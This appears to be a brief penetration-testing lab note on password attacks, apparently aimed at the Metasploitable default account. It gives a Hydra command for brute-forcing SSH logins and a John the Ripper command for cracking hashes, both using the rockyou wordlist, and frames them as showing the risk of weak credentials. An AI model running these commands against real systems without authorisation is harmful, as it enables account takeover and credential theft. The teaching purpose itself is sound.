# Password Attacks

## Brute-force SSH with Hydra
```bash
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://<target-ip>
```

## Crack hashes with John the Ripper
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

Demonstrates the risk of weak/default credentials and unsalted/weak password hashes.
